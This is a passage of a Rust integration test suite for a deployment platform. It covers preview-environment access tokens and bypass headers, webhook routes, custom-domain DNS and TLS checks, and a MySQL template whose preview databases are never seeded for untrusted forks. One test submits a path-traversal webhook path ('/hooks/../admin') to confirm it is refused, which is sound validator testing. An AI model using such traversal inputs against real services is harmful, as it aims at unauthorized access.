    assert_eq!(r.headers()["location"], "/pricing?plan=pro", "the token leaves the URL");
    let set = r.headers()["set-cookie"].to_str().unwrap().to_string();
    assert!(set.starts_with(&format!("roll_access_pr-7={token};")) && set.contains("HttpOnly") && set.contains("SameSite=Lax") && !set.contains("Domain"), "{set}");
    let r = get("/pricing", Some(&format!("theme=dark; roll_access_pr-7={token}"))).await.unwrap();
    assert_eq!(r.status(), StatusCode::OK);
    assert_eq!(r.headers()["x-robots-tag"], "noindex");
    let body: Value = serde_json::from_slice(&r.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!(body["cookie"], "theme=dark", "the app never sees the token");
    // An automation's bypass (CI's end-to-end tests): its header lets a request in, no cookie.
    let bypass = "ci-bypass-secret-0123456789";
    let sha = { use sha2::Digest; sha2::Sha256::digest(bypass.as_bytes()).iter().map(|b| format!("{b:02x}")).collect::<String>() };
    let (st, _) = call(&w.api, "PUT", &base, Some(json!({"access": {"token": token, "bypass_sha256": sha}}))).await;
    assert_eq!(st, StatusCode::OK);
    let with = |v: &str| {
        let r = Request::builder().uri("/").header("host", host(&env["url"])).header("x-roll-preview-bypass", v).body(Body::empty()).unwrap();
        w.public.clone().oneshot(r)
    };
    let r = with(bypass).await.unwrap();
    assert_eq!(r.status(), StatusCode::OK);
    let body: Value = serde_json::from_slice(&r.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert!(!body.to_string().contains(bypass), "the app never sees the bypass");
    assert_eq!(with("not-the-secret").await.unwrap().status(), StatusCode::UNAUTHORIZED);
    // A webhook URL (roll previews' `roll_hook`, for Stripe's and GitHub's), on a pv- environment
    // only: its exact path with its token, any method, no cookie, the token out of the query the
    // app sees.
    let hook = "whsec-preview-0123456789";
    let hsha = { use sha2::Digest; sha2::Sha256::digest(hook.as_bytes()).iter().map(|b| format!("{b:02x}")).collect::<String>() };
    let webhooks = |path: &str| json!({"ephemeral": true, "access": {"token": token, "webhooks": [{"path": path, "token_sha256": hsha}]}});
    assert_eq!(call(&w.api, "PUT", &base, Some(webhooks("/hooks/stripe"))).await.0, StatusCode::BAD_REQUEST, "a pv- environment's only");
    let pv = format!("/v1/apps/services/{id}/environments/pv-7");
    assert_eq!(call(&w.api, "PUT", &pv, Some(webhooks("/hooks/../admin"))).await.0, StatusCode::BAD_REQUEST);
    let (st, e2) = call(&w.api, "PUT", &pv, Some(webhooks("/hooks/stripe"))).await;
    assert_eq!((st, e2["webhook_paths"].clone()), (StatusCode::OK, json!(["/hooks/stripe"])), "{e2}");
    assert!(!e2.to_string().contains(&hsha), "never its hash");
    call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"teardown": "exit 0"}}))).await;
    let (_, pd) = call(&w.api, "POST", &format!("{pv}/deploys"), Some(json!({}))).await;
    settled(&w, &id, "pv-7", pd["id"].as_str().unwrap()).await;
    let post = |path: &str| {
        let r = Request::builder().method("POST").uri(path).header("host", host(&e2["url"])).body(Body::from("{}")).unwrap();
        w.public.clone().oneshot(r)
    };
    let r = post(&format!("/hooks/stripe?a=1&roll_hook={hook}")).await.unwrap();
    assert!(r.status() == StatusCode::OK && r.headers().get("set-cookie").is_none(), "{:?}", r.headers());
    let body: Value = serde_json::from_slice(&r.into_body().collect().await.unwrap().to_bytes()).unwrap();
    assert_eq!((body["path"].as_str(), body["query"].as_str()), (Some("/hooks/stripe"), Some("a=1")), "{body}");
    assert_eq!(post(&format!("/hooks/other?roll_hook={hook}")).await.unwrap().status(), StatusCode::UNAUTHORIZED, "one exact path");
    assert_eq!(post("/hooks/stripe?roll_hook=wrong").await.unwrap().status(), StatusCode::UNAUTHORIZED);
    // Its teardown command (Heroku's pr-predestroy) runs once before it's deleted, in its live
    // image.
    assert_eq!(call(&w.api, "DELETE", &pv, None).await.0, StatusCode::NO_CONTENT);
    assert_eq!(w.fake.commands_made.lock().iter().filter(|(c, _, _)| c == "exit 0").count(), 1, "{:?}", w.fake.commands_made.lock());
    let (st, _) = call(&w.api, "DELETE", &base, None).await;
    assert_eq!(st, StatusCode::NO_CONTENT);
    assert!(!w.fake.instances(&id).iter().any(|(_, dep, _)| *dep == d["id"]), "its instances are gone");
    assert_eq!(call(&w.api, "GET", &base, None).await.0, StatusCode::NOT_FOUND);
    let (_, all) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments"), None).await;
    assert_eq!(all.as_array().unwrap().len(), 1, "production stays");
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_custom_domain_routes_once_its_dns_points_at_roll() {
    let w = world().await;
    let (svc, _) = image_service(&w, "www", json!({"port": 80})).await;
    let base = format!("/v1/apps/services/{}/environments/production/domains", svc["id"].as_str().unwrap());
    let (st, d) = call(&w.api, "POST", &base, Some(json!({"hostname": "www.example.com"}))).await;
    assert_eq!(st, StatusCode::CREATED, "{d}");
    assert_eq!(d["status"], "pending");
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"hostname": "x.apps.localhost"}))).await.0, StatusCode::BAD_REQUEST, "roll's own names can't be added");
    assert_eq!(visit(&w, "www.example.com", "/").await.0, StatusCode::NOT_FOUND, "not before it's verified");
    // Pointed at the old host: the check says where it points, not only that it doesn't.
    w.dns.add("www.example.com", "CNAME", "old.herokudns.com");
    let (_, v) = call(&w.api, "POST", &format!("{base}/www.example.com/verify"), None).await;
    assert!(v["error"].as_str().unwrap().starts_with("www.example.com points at old.herokudns.com instead of"), "{v}");
    w.dns.add("www.example.com", "CNAME", d["target"].as_str().unwrap());
    let (_, v) = call(&w.api, "POST", &format!("{base}/www.example.com/verify"), None).await;
    assert_eq!(v["status"], "active", "{v}");
    let ev = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    assert!(ev["events"].as_array().unwrap().iter().any(|e| e["kind"] == "domain.active" && e["data"]["hostname"] == "www.example.com"), "{ev}");
    assert_eq!(visit(&w, "www.example.com", "/x").await.0, StatusCode::OK);
    // The certificate: the provider heard of the hostname only once it was accepted (never the
    // refused one), and verifying reads where its certificate is.
    assert_eq!((d["tls"].as_str(), d["tls_error"].as_str()), (Some("pending"), Some("waiting for HTTP validation")), "{d}");
    // A certificate that fails is an event once (checks that still find it failed aren't).
    w.tls.failed.lock().push(("www.example.com".into(), "CAA forbids the issuer".into()));
    for _ in 0..2 {
        call(&w.api, "POST", &format!("{base}/www.example.com/verify"), None).await;
    }
    let ev = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    let failed: Vec<&Value> = ev["events"].as_array().unwrap().iter().filter(|e| e["kind"] == "domain.tls_failed").collect();
    assert!(failed.len() == 1 && failed[0]["data"]["error"] == "CAA forbids the issuer", "{ev}");
    w.tls.failed.lock().clear();
    w.tls.issued.lock().push("www.example.com".into());
    let (_, v) = call(&w.api, "POST", &format!("{base}/www.example.com/verify"), None).await;
    assert_eq!((v["tls"].as_str(), &v["tls_error"]), (Some("issued"), &Value::Null), "{v}");
    assert!(w.tls.calls.lock().iter().all(|c| c.ends_with(" www.example.com")), "{:?}", w.tls.calls.lock());
    assert_eq!(call(&w.api, "DELETE", &format!("{base}/www.example.com"), None).await.0, StatusCode::NO_CONTENT);
    assert_eq!(w.tls.calls.lock().last().map(String::as_str), Some("remove www.example.com"));
    // One still unverified a day before it's removed: its owner is told, once, with why.
    call(&w.api, "POST", &base, Some(json!({"hostname": "shop.example.com"}))).await;
    call(&w.api, "POST", &format!("{base}/shop.example.com/verify"), None).await;
    assert_eq!(w.apps.db(|s| s.warn_domain_claims(i64::MAX)).await.unwrap(), 1);
    assert_eq!(w.apps.db(|s| s.warn_domain_claims(i64::MAX)).await.unwrap(), 0);
    let ev = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    let warned = ev["events"].as_array().unwrap().iter().find(|e| e["kind"] == "domain.expiring").cloned().unwrap_or_default();
    assert!(warned["data"]["error"].as_str().is_some_and(|e| e.contains("no CNAME")), "{warned}");
    let id = svc["id"].as_str().unwrap().to_string();
    let add = |h: &'static str| {
        let (w, base) = (&w, base.clone());
        async move {
            let (_, d) = call(&w.api, "POST", &base, Some(json!({ "hostname": h }))).await;
            w.dns.add(h, "CNAME", d["target"].as_str().unwrap());
            w.dns.add(&format!("_roll-challenge.{h}"), "TXT", d["token"].as_str().unwrap());
            assert_eq!(call(&w.api, "POST", &format!("{base}/{h}/verify"), None).await.1["status"], "active");
        }
    };
    // One can redirect to another hostname of its environment (www → apex): a 308 with the path
    // and query; a loop is refused.
    add("www.example.org").await;
    add("example.org").await;
    let (st, d) = call(&w.api, "PATCH", &format!("{base}/www.example.org"), Some(json!({"redirect_to": "example.org"}))).await;
    assert_eq!((st, d["redirect_to"].as_str()), (StatusCode::OK, Some("example.org")), "{d}");
    let req = Request::builder().uri("/pricing?plan=pro").header("host", "www.example.org").body(Body::empty()).unwrap();
    let r = w.public.clone().oneshot(req).await.unwrap();
    assert_eq!((r.status(), r.headers()["location"].to_str().unwrap()), (StatusCode::PERMANENT_REDIRECT, "http://example.org/pricing?plan=pro"));
    assert_eq!(visit(&w, "example.org", "/").await.0, StatusCode::OK, "the apex serves");
    assert_eq!(call(&w.api, "PATCH", &format!("{base}/example.org"), Some(json!({"redirect_to": "www.example.org"}))).await.0, StatusCode::BAD_REQUEST, "no loop");
    // One sent to another of the app's ports (Railway's target port): from the next deploy that
    // host's requests reach that port of the same instance; the service's own names stay on its port.
    let h = "admin.example.org";
    add(h).await;
    let (st, d) = call(&w.api, "PATCH", &format!("{base}/{h}"), Some(json!({"port": 9000}))).await;
    assert_eq!((st, &d["port"]), (StatusCode::OK, &json!(9000)), "{d}");
    assert_eq!(visit(&w, h, "/").await.0, StatusCode::BAD_GATEWAY, "not published by the live deployment yet");
    let (_, r) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/redeploy"), Some(json!({}))).await;
    settled(&w, &id, "production", r["id"].as_str().unwrap()).await;
    // Its instances take requests a moment after the switch (as `visit_deployment` waits).
    let (mut st, mut body) = visit(&w, h, "/").await;
    for _ in 0..200 {
        if st == StatusCode::OK {
            break;
        }
        tokio::time::sleep(Duration::from_millis(20)).await;
        (st, body) = visit(&w, h, "/").await;
    }
    assert_eq!((st, &body["port"]), (StatusCode::OK, &json!(9000)), "{body}");
    let (st, body) = visit(&w, &host(&svc["environments"][0]["url"]), "/").await;
    assert_eq!((st, &body["port"]), (StatusCode::OK, &json!(80)), "the service's own name: {body}");
    // A wildcard serves every name one label under it once its DNS points at roll, after any
    // exact domain; where certificates can't be wildcards it's refused, not left pending.
    let (st, e) = call(&w.api, "POST", &base, Some(json!({"hostname": "*.example.net"}))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "no DNS-01 here: {e}");
    w.tls.dns01.store(true, Ordering::SeqCst);
    let (st, d) = call(&w.api, "POST", &base, Some(json!({"hostname": "*.Example.net."}))).await;
    assert_eq!((st, d["hostname"].as_str()), (StatusCode::CREATED, Some("*.example.net")), "{d}");
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"hostname": "*.*.example.net"}))).await.0, StatusCode::BAD_REQUEST);
    // Its CNAME (the wildcard record itself) routes it; the proof can be the TXT on the name under it.
    w.dns.add("_roll-challenge.example.net", "TXT", d["token"].as_str().unwrap());
    assert_eq!(call(&w.api, "POST", &format!("{base}/*.example.net/verify"), None).await.1["status"], "active");
    let me = |(_, b): (StatusCode, Value)| b["instance"].as_str().unwrap_or("").to_string();
    assert!(me(visit(&w, "store.example.net", "/").await).contains(&id[4..]));
    assert_eq!(visit(&w, "a.b.example.net", "/").await.0, StatusCode::NOT_FOUND, "one label only");
    let (api, _) = image_service(&w, "api", json!({"port": 80})).await;
    let api_domains = format!("/v1/apps/services/{}/environments/production/domains", api["id"].as_str().unwrap());
    let (_, x) = call(&w.api, "POST", &api_domains, Some(json!({"hostname": "api.example.net"}))).await;
    w.dns.add("_roll-challenge.api.example.net", "TXT", x["token"].as_str().unwrap());
    call(&w.api, "POST", &format!("{api_domains}/api.example.net/verify"), None).await;
    assert!(me(visit(&w, "api.example.net", "/").await).contains(&api["id"].as_str().unwrap()[4..]), "an exact name comes first");
}

/// A link puts its resource's variables (or credentials it made for itself, once, revoked when it
/// goes) in the service's environment (prefixed when asked; a Postgres URL's parts too),
/// and a running instance has them; a resource that doesn't exist can't be linked.
/// MySQL from its template (README, "MySQL"): a private TCP image service on a volume that never
/// sleeps, its passwords generated and sealed, which can't be made public. A service that links it
/// gets `DATABASE_URL` and its parts, read at each deploy, so a new password is in the next one.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn the_mysql_template_makes_a_private_database_a_link_reaches() {
    let w = world().await;
    let (st, e) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "open", "template": "mysql", "run": {"public": true} }))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{e}");
    let (st, db) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "db", "template": "mysql" }))).await;
    assert_eq!(st, StatusCode::CREATED, "{db}");
    let id = db["id"].as_str().unwrap().to_string();
    assert_eq!(db["template"], "mysql");
    assert_eq!(db["source"]["image"].as_str(), Some(apps_build::templates::MYSQL_IMAGE), "pinned by digest: {db}");
    let run = &db["run"];
    assert_eq!((&run["port"], &run["tcp"], &run["public"], &run["min_instances"], &run["max_instances"]), (&json!(3306), &json!(true), &json!(false), &json!(1), &json!(1)), "{run}");
    assert_eq!((&run["volume"]["mount"], &run["volume"]["backups"]["every_hours"]), (&json!("/var/lib/mysql"), &json!(24)), "{run}");
    settled(&w, &id, "production", db["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let (_, env) = call(&w.api, "GET", &format!("/v1/apps/services/{id}/environments/production"), None).await;
    assert!(env["url"].is_null() && env["tcp"].is_null(), "on the project's network only: {env}");
    // Made and sealed: listed by name, never a value.
    let base = format!("/v1/apps/services/{id}/environments/production");
    let (_, listed) = call(&w.api, "GET", &format!("{base}/variables"), None).await;
    for n in ["MYSQL_ROOT_PASSWORD", "MYSQL_PASSWORD", "MYSQL_USER", "MYSQL_DATABASE"] {
        assert!(listed["vars"].as_array().unwrap().iter().any(|x| x["name"] == n && x["sealed"] == true), "{n}: {listed}");
    }
    let (_, values) = call(&w.api, "GET", &format!("{base}/variables/values"), None).await;
    assert!(values.get("MYSQL_PASSWORD").is_none() && values.get("MYSQL_ROOT_PASSWORD").is_none(), "{values}");
    // Never public, whoever asks.
    let (st, e) = call(&w.api, "PATCH", &format!("/v1/apps/services/{id}"), Some(json!({"run": {"public": true}}))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{e}");
    // A linked service gets the database's URL and its parts.
    let (app, _) = image_service(&w, "blog", json!({"port": 80})).await;
    let app_id = app["id"].as_str().unwrap().to_string();
    let (st, l) = call(&w.api, "PUT", &format!("/v1/apps/services/{app_id}/links/service/{id}"), Some(json!({}))).await;
    assert_eq!((st, &l["vars"]), (StatusCode::OK, &json!(["DATABASE_URL", "MYSQL_HOST", "MYSQL_PORT", "MYSQL_USER", "MYSQL_PASSWORD", "MYSQL_DATABASE"])), "{l}");
    let app_base = format!("/v1/apps/services/{app_id}/environments/production");
    let (_, v) = call(&w.api, "GET", &format!("{app_base}/variables/values"), None).await;
    let password = v["MYSQL_PASSWORD"].as_str().unwrap_or_else(|| panic!("{v}")).to_string();
    assert_eq!(password.len(), 32, "generated");
    assert_eq!(v["DATABASE_URL"], format!("mysql://app:{password}@db.production.internal:3306/app"), "{v}");
    assert_eq!((&v["MYSQL_HOST"], &v["MYSQL_PORT"], &v["MYSQL_DATABASE"]), (&json!("db.production.internal"), &json!("3306"), &json!("app")), "{v}");
    // A password set anew on the database is what the next deploy reads.
    call(&w.api, "PATCH", &format!("{base}/variables"), Some(json!({"set": {"MYSQL_PASSWORD": "rotated-0123456789"}}))).await;
    call(&w.api, "PATCH", &format!("{app_base}/variables"), Some(json!({"set": {"FAKE_ECHO": "DATABASE_URL"}}))).await;
    let (_, r) = call(&w.api, "POST", &format!("{app_base}/redeploy"), Some(json!({}))).await;
    settled(&w, &app_id, "production", r["id"].as_str().unwrap()).await;
    let (st, body) = visit_deployment(&w, &host(&app["environments"][0]["url"]), r["id"].as_str().unwrap()).await;
    assert_eq!((st, &body["vars"]["DATABASE_URL"]), (StatusCode::OK, &json!("mysql://app:rotated-0123456789@db.production.internal:3306/app")), "{body}");
    // roll.toml names it the same way, and exports it back as the template.
    let (st, imp) = call(&w.api, "POST", "/v1/apps/import", Some(json!({ "roll_toml": "[apps.db]\ntemplate = \"mysql\"\n[apps.blog]\nimage = \"ghost:6\"\nlinks = [\"db\"]\n" }))).await;
    assert_eq!(st, StatusCode::OK, "{imp}");
    assert_eq!((&imp["apps"]["db"]["template"], &imp["apps"]["db"]["source"]["image"], &imp["apps"]["blog"]["links"][0]["kind"]), (&json!("mysql"), &json!(apps_build::templates::MYSQL_IMAGE), &json!("service")), "{imp}");
    let (st, out) = call(&w.api, "POST", &format!("/v1/apps/projects/{}/export", w.project), Some(json!({}))).await;
    assert_eq!(st, StatusCode::OK, "{out}");
    let file = apps_build::project::parse_project(out["roll_toml"].as_str().unwrap()).unwrap();
    assert_eq!((file.apps["db"].template.as_deref(), file.apps["db"].image.as_deref(), file.apps["blog"].links.as_slice()), (Some("mysql"), None, &["db".to_string()][..]), "{}", out["roll_toml"]);
}

/// Templates in previews (README, "Templates in previews"): a preview of a service that links a
/// template gets an environment of the template's of its own name, with passwords of its own
/// (sealed, never the base's), asleep with the preview, never backed up, and deleted once no
/// preview links it (unless a person kept it). Seeding it from the base's backup is a restore
/// `from` the base, only into a preview roll previews said is the repo's own code (failing
/// closed); and a project's template previews are capped.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_preview_gets_a_database_of_its_own_from_a_template_it_links() {
    let w = world_full(|cfg| cfg.template_previews = 4, true, |_| {}).await;
    let (_, db) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "db", "template": "mysql" }))).await;
    let id = db["id"].as_str().unwrap().to_string();
    settled(&w, &id, "production", db["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let (app, _) = image_service(&w, "blog", json!({"port": 80})).await;
    let app_id = app["id"].as_str().unwrap().to_string();
    call(&w.api, "PUT", &format!("/v1/apps/services/{app_id}/links/service/{id}"), Some(json!({}))).await;
    let values = |svc: &str, env: &str| {
        let (api, path) = (w.api.clone(), format!("/v1/apps/services/{svc}/environments/{env}/variables/values"));
        async move { call(&api, "GET", &path, None).await.1 }
    };
    let production = values(&app_id, "production").await;
    // Production's database backed up: what a preview may be seeded from.
    w.fake.put_volume(&apps_control::volume_name(&id, "production"), b"production's rows");
    let (st, b) = call(&w.api, "POST", &format!("/v1/apps/services/{id}/environments/production/volume/backups"), None).await;
    assert_eq!(st, StatusCode::CREATED, "{b}");
    // roll previews makes the preview (the operator, in process): the database gets pv-1 too.
    let operator = |method: &str, path: String, body: Value| {
        let mut r = Request::builder().method(method).uri(path).header("content-type", "application/json").body(Body::from(body.to_string())).unwrap();
        r.extensions_mut().insert(roll_auth::Operator);
        let api = w.api.clone();
        async move {
            let resp = api.oneshot(r).await.unwrap();
            let st = resp.status();
            (st, serde_json::from_slice::<Value>(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null))
        }
    };
    let pv = |svc: &str, env: &str| format!("/v1/apps/services/{svc}/environments/{env}");
    let (st, e) = operator("PUT", pv(&app_id, "pv-1"), json!({"ephemeral": true, "access": {"token": "t-1234567890123456789012", "untrusted": true}})).await;
    assert_eq!(st, StatusCode::OK, "{e}");
    let (st, dbpv) = call(&w.api, "GET", &pv(&id, "pv-1"), None).await;
    assert_eq!((st, &dbpv["ephemeral"], &dbpv["run"]["min_instances"]), (StatusCode::OK, &json!(true), &json!(0)), "asleep when nothing uses it: {dbpv}");
    let v = values(&app_id, "pv-1").await;
    let password = v["MYSQL_PASSWORD"].as_str().unwrap_or_else(|| panic!("{v}"));
    assert!(password.len() == 32 && v["MYSQL_PASSWORD"] != production["MYSQL_PASSWORD"], "its own: {v}");
    assert_eq!(v["DATABASE_URL"], format!("mysql://app:{password}@db.pv-1.internal:3306/app"), "{v}");
    let (_, listed) = call(&w.api, "GET", &format!("{}/variables", pv(&id, "pv-1")), None).await;
    assert!(["MYSQL_ROOT_PASSWORD", "MYSQL_PASSWORD"].iter().all(|n| listed["vars"].as_array().unwrap().iter().any(|x| x["name"] == *n && x["sealed"] == true)), "{listed}");
    let dep = get_until(&w.api, &pv(&id, "pv-1"), |e| e["latest"]["id"].is_string()).await["latest"]["id"].as_str().unwrap().to_string();
    assert_eq!(settled(&w, &id, "pv-1", &dep).await["status"], "active");
    // Never backed up.
    assert_eq!(call(&w.api, "POST", &format!("{}/volume/backups", pv(&id, "pv-1")), None).await.0, StatusCode::CONFLICT);
    // A fork's preview is never seeded from production: its code would read production's rows.
    let pv1_volume = apps_control::volume_name(&id, "pv-1");
    let (st, e) = call(&w.api, "POST", &format!("{}/volume/backups/latest/restore", pv(&id, "pv-1")), Some(json!({"from": "production"}))).await;
    assert_eq!(st, StatusCode::FORBIDDEN, "{e}");
    assert!(w.fake.volume(&pv1_volume).is_none_or(|v| v != b"production's rows"), "untouched");
    // Nor once the project's previews turn public (`access: null`): its trust isn't its access.
    assert_eq!(operator("PUT", pv(&app_id, "pv-1"), json!({"access": null})).await.0, StatusCode::OK);
    assert_eq!(call(&w.api, "POST", &format!("{}/volume/backups/latest/restore", pv(&id, "pv-1")), Some(json!({"from": "production"}))).await.0, StatusCode::FORBIDDEN);
    // Nor anything of its own name's.
    assert_eq!(call(&w.api, "POST", &format!("{}/volume/backups/latest/restore", pv(&id, "pv-1")), None).await.0, StatusCode::FORBIDDEN);
    // A public preview nobody said is the repo's own counts as a fork's (fails closed).
    let (st, e) = operator("PUT", pv(&app_id, "pv-3"), json!({"ephemeral": true})).await;
    assert_eq!(st, StatusCode::OK, "{e}");
    assert_eq!(call(&w.api, "POST", &format!("{}/volume/backups/latest/restore", pv(&id, "pv-3")), Some(json!({"from": "production"}))).await.0, StatusCode::FORBIDDEN);
    // Trust is roll previews' to say (the operator's), and a preview's only.
    assert_eq!(call(&w.api, "PUT", &pv(&app_id, "pv-3"), Some(json!({"untrusted": false}))).await.0, StatusCode::FORBIDDEN);
    assert_eq!(operator("PUT", pv(&app_id, "production"), json!({"untrusted": false})).await.0, StatusCode::BAD_REQUEST);
    // A public preview of the repo's own code is, from the base's latest backup.
    operator("PUT", pv(&app_id, "pv-2"), json!({"ephemeral": true, "untrusted": false})).await;
    let (st, r) = call(&w.api, "POST", &format!("{}/volume/backups/latest/restore", pv(&id, "pv-2")), Some(json!({"from": "production"}))).await;
    assert_eq!((st, &r["id"]), (StatusCode::OK, &b["id"]), "{r}");
    assert_eq!(w.fake.volume(&apps_control::volume_name(&id, "pv-2")).as_deref(), Some(&b"production's rows"[..]));
    assert_eq!(call(&w.api, "GET", &format!("{}/volume/backups", pv(&id, "pv-2")), None).await.1, json!([]), "nothing backed up before the restore either");
    // A template preview has no backups of its own to restore.
    assert_eq!(call(&w.api, "POST", &format!("{}/volume/backups/latest/restore", pv(&id, "pv-2")), None).await.0, StatusCode::CONFLICT);
    // Asleep with the preview.
    call(&w.api, "POST", &format!("{}/wake", pv(&id, "pv-1")), Some(json!({}))).await;
    call(&w.api, "POST", &format!("{}/sleep", pv(&app_id, "pv-1")), Some(json!({}))).await;
    let (_, dbpv) = call(&w.api, "GET", &pv(&id, "pv-1"), None).await;
    assert!(dbpv["instances"].as_array().unwrap().iter().all(|i| i["state"] != "running"), "{dbpv}");
    // A person's own ephemeral environment (not a preview's) is seeded as any is.
    assert_eq!(call(&w.api, "PUT", &pv(&id, "qa"), Some(json!({"ephemeral": true}))).await.0, StatusCode::OK);
    let (st, r) = call(&w.api, "POST", &format!("{}/volume/backups/latest/restore", pv(&id, "qa")), Some(json!({"from": "production"}))).await;
    assert_eq!(st, StatusCode::OK, "{r}");
    // A fifth open one is past the project's cap: refused, nothing made.
    let (st, e) = operator("PUT", pv(&app_id, "pv-4"), json!({"ephemeral": true})).await;
    assert_eq!((st, &e["code"]), (StatusCode::CONFLICT, &json!("limit_reached")), "{e}");
    assert_eq!(call(&w.api, "GET", &pv(&app_id, "pv-4"), None).await.0, StatusCode::NOT_FOUND);
    // A template's production is never ephemeral, and only roll previews makes an existing
    // environment of it so.
    assert_eq!(call(&w.api, "PUT", &pv(&id, "production"), Some(json!({"ephemeral": true}))).await.0, StatusCode::FORBIDDEN);
    assert_eq!(operator("PUT", pv(&id, "production"), json!({"ephemeral": true})).await.0, StatusCode::BAD_REQUEST);
    // Deleted once the preview that linked it is: the pass, and nothing of it backed up.
    assert_eq!(call(&w.api, "DELETE", &pv(&app_id, "pv-1"), None).await.0, StatusCode::NO_CONTENT);
    w.apps.revoke_pass(code_sql::now_ms()).await;
    assert_eq!(call(&w.api, "GET", &pv(&id, "pv-1"), None).await.0, StatusCode::NOT_FOUND);
    assert!(w.fake.volume(&pv1_volume).is_none(), "its volume went");
    let objects = w.apps.deps.objects.as_ref().unwrap();
    assert_eq!(objects.list(&format!("apps/volumes/{id}/pv-1/")).await.unwrap(), vec![], "never backed up, not even as it went");
    assert_eq!(objects.list(&format!("apps/volumes/{id}/")).await.unwrap().len(), 1, "production's own only");
    // One a person kept (`ephemeral: false`) isn't deleted with its preview.
    assert_eq!(call(&w.api, "PUT", &pv(&id, "pv-2"), Some(json!({"ephemeral": false}))).await.0, StatusCode::OK);
    assert_eq!(call(&w.api, "DELETE", &pv(&app_id, "pv-2"), None).await.0, StatusCode::NO_CONTENT);
    w.apps.revoke_pass(code_sql::now_ms()).await;
    assert_eq!(call(&w.api, "GET", &pv(&id, "pv-2"), None).await.0, StatusCode::OK, "kept");
    // Keeping a fork's preview database doesn't make it seedable: it's still the preview's.
    assert_eq!(call(&w.api, "PUT", &pv(&id, "pv-3"), Some(json!({"ephemeral": false}))).await.0, StatusCode::OK);
    assert_eq!(call(&w.api, "POST", &format!("{}/volume/backups/latest/restore", pv(&id, "pv-3")), Some(json!({"from": "production"}))).await.0, StatusCode::FORBIDDEN);
    // A preview that stops being the repo's own code loses what was seeded into it while it was:
    // deleted before the answer, and made again empty.
    let (st, e) = operator("PUT", pv(&app_id, "pv-2"), json!({"ephemeral": true, "untrusted": true})).await;
    assert_eq!(st, StatusCode::OK, "{e}");
    let (_, again) = call(&w.api, "GET", &pv(&id, "pv-2"), None).await;
    assert_eq!(again["ephemeral"], true, "made again for the preview: {again}");
    assert!(w.fake.volume(&apps_control::volume_name(&id, "pv-2")).is_none_or(|v| v != b"production's rows"), "production's rows went");
    assert_eq!(objects.list(&format!("apps/volumes/{id}/pv-2/")).await.unwrap(), vec![], "and no backup of them stays");
    // Nothing is restored into it now, its own name's backups included.
    assert_eq!(call(&w.api, "POST", &format!("{}/volume/backups/latest/restore", pv(&id, "pv-2")), Some(json!({}))).await.0, StatusCode::FORBIDDEN);
}

/// With `ROLL_APPS_TEMPLATE_PREVIEWS=0` no template preview runs, and a preview still comes up:
/// the template's own `pv-` environment (roll previews makes one for each service) is made, and a
/// deploy into it is answered `inactive` with nothing started; the linking service goes without
/// the link's variables.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn with_no_template_previews_a_preview_comes_up_without_its_database() {
    let w = world_with(|cfg| cfg.template_previews = 0).await;
    let (_, db) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "db", "template": "mysql" }))).await;
    let id = db["id"].as_str().unwrap().to_string();
    settled(&w, &id, "production", db["environments"][0]["latest"]["id"].as_str().unwrap()).await;
    let (app, _) = image_service(&w, "blog", json!({"port": 80})).await;
    let app_id = app["id"].as_str().unwrap().to_string();
    call(&w.api, "PUT", &format!("/v1/apps/services/{app_id}/links/service/{id}"), Some(json!({}))).await;
    let pv = |svc: &str| format!("/v1/apps/services/{svc}/environments/pv-1");
    let mut skipped = String::new();
    for svc in [&id, &app_id] {
        let (st, e) = call(&w.api, "PUT", &pv(svc), Some(json!({"ephemeral": true}))).await;
        assert_eq!(st, StatusCode::OK, "{e}");
        let (st, d) = call(&w.api, "POST", &format!("{}/deploys", pv(svc)), Some(json!({}))).await;
        assert!(st.is_success(), "{d}");
        let d = settled(&w, svc, "pv-1", d["id"].as_str().unwrap()).await;
        assert_eq!(d["status"], if *svc == id { "inactive" } else { "active" }, "{d}");
        if *svc == id {
            skipped = d["id"].as_str().unwrap().to_string();
        }
    }
    assert!(w.fake.instances(&id).iter().all(|(_, dep, _)| *dep != skipped), "nothing of pv-1 started");
    // Nor by any other way in: production's image promoted into it would run without passwords.
    let (st, e) = call(&w.api, "POST", &format!("{}/promote", pv(&id)), Some(json!({"from": "production"}))).await;
    assert_eq!(st, StatusCode::CONFLICT, "{e}");
    let (_, v) = call(&w.api, "GET", &format!("{}/variables/values", pv(&app_id)), None).await;
    assert!(v.get("DATABASE_URL").is_none(), "{v}");
}

/// A template's password rotated in place (README, "MySQL", "Rotating the password"): changed in
/// the running server first, with the new password in the command's environment only, then
/// stored, and the services that link it redeployed with it. The old one is revoked only once no
/// deployment from before runs in any of them: a linked service whose redeploy failed keeps it
/// working, and a second rotation waits meanwhile. MySQL's user keeps its name (dual passwords);
/// MongoDB's and RabbitMQ's swap to a second user and drop the first.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_template_password_rotates_in_place_and_the_old_one_goes_after_the_switch() {
    let w = world().await;
    let (st, db) = call(&w.api, "POST", "/v1/apps/services", Some(json!({ "project": w.project, "name": "db", "template": "mysql" }))).await;
    assert_eq!(st, StatusCode::CREATED, "{db}");
    let id = db["id"].as_str().unwrap().to_string();
